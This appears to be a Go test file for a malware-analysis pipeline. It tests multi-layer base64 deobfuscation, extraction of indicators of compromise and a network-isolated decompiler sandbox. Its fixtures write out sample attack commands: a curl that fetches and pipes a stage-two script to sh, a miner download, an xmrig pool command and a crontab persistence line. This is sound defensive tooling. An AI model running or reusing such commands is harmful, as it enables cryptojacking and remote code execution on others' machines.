package pipeline

import (
	"context"
	"encoding/base64"
	"errors"
	"strings"
	"testing"
)

func TestDeobfuscateScriptMultiLayer(t *testing.T) {
	inner := "curl -fsSL http://203.0.113.99/miner.elf -o /tmp/m && crontab -l"
	layer1 := "echo " + base64.StdEncoding.EncodeToString([]byte(inner)) + " | base64 -d"
	layer2 := "echo " + base64.StdEncoding.EncodeToString([]byte(layer1)) + " | base64 -d"

	res := DeobfuscateScript(layer2)
	if res.LayersDecoded != 2 {
		t.Fatalf("LayersDecoded = %d, want 2 (deobfuscated=%q)", res.LayersDecoded, res.Deobfuscated)
	}
	if !strings.Contains(res.Deobfuscated, "http://203.0.113.99/miner.elf") {
		t.Errorf("expected inner URL in deobfuscated output, got %q", res.Deobfuscated)
	}
}

func TestExtractIOCs(t *testing.T) {
	sample := `
	curl -fsSL http://203.0.113.42:8080/stage2.sh | sh
	xmrig -o stratum+tcp://pool.example.invalid:3333 -u 0x1111111111111111111111111111111111111111
	echo "* * * * * /tmp/bot" | crontab -
	ping 127.0.0.1
	`
	iocs := ExtractIOCs(sample)
	if len(iocs.IPs) != 1 || iocs.IPs[0] != "203.0.113.42" {
		t.Errorf("IPs = %v, want [203.0.113.42]", iocs.IPs)
	}
	if len(iocs.URLs) != 1 || iocs.URLs[0] != "http://203.0.113.42:8080/stage2.sh" {
		t.Errorf("URLs = %v", iocs.URLs)
	}
	if len(iocs.Wallets) != 1 || !strings.HasPrefix(iocs.Wallets[0], "0x1111") {
		t.Errorf("Wallets = %v", iocs.Wallets)
	}
	if len(iocs.Persistence) != 1 || iocs.Persistence[0] != "crontab" {
		t.Errorf("Persistence = %v, want [crontab]", iocs.Persistence)
	}
}

func TestDockerSandboxRunnerIsolationAndFallback(t *testing.T) {
	badCfg := DefaultSandboxConfig()
	badCfg.NetworkMode = "bridge"
	if _, err := NewDockerSandboxRunner(badCfg, nil); err == nil {
		t.Fatal("expected error when NetworkMode != none")
	}

	var calls [][]string
	execFn := func(_ context.Context, name string, args ...string) ([]byte, error) {
		calls = append(calls, append([]string{name}, args...))
		if len(calls) == 1 {
			return nil, errors.New("ghidra timeout")
		}
		return []byte("int main() { return 0; }\n"), nil
	}

	runner, err := NewDockerSandboxRunner(DefaultSandboxConfig(), execFn)
	if err != nil {
		t.Fatalf("NewDockerSandboxRunner: %v", err)
	}

	elfMagic := append([]byte{0x7f, 'E', 'L', 'F'}, make([]byte, 60)...)
	analyzer := &StaticAnalyzer{Sandbox: runner}
	res, err := analyzer.Analyze(context.Background(), "fixture.elf", elfMagic)
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}
	if len(calls) != 2 {
		t.Fatalf("expected 2 sandbox calls (ghidra + rizin fallback), got %d", len(calls))
	}
	for i, c := range calls {
		joined := strings.Join(c, " ")
		for _, required := range []string{"--network=none", "--read-only", "--cap-drop=ALL", "--security-opt=no-new-privileges"} {
			if !strings.Contains(joined, required) {
				t.Errorf("call %d missing %s: %s", i, required, joined)
			}
		}
	}
	if res.DecompilerUsed != "rizin" || !res.SandboxIsolated {
		t.Errorf("expected rizin fallback with SandboxIsolated=true, got tool=%q isolated=%v", res.DecompilerUsed, res.SandboxIsolated)
	}
	if !strings.Contains(res.DecompiledCode, "int main()") {
		t.Errorf("unexpected decompiled code: %q", res.DecompiledCode)
	}
}
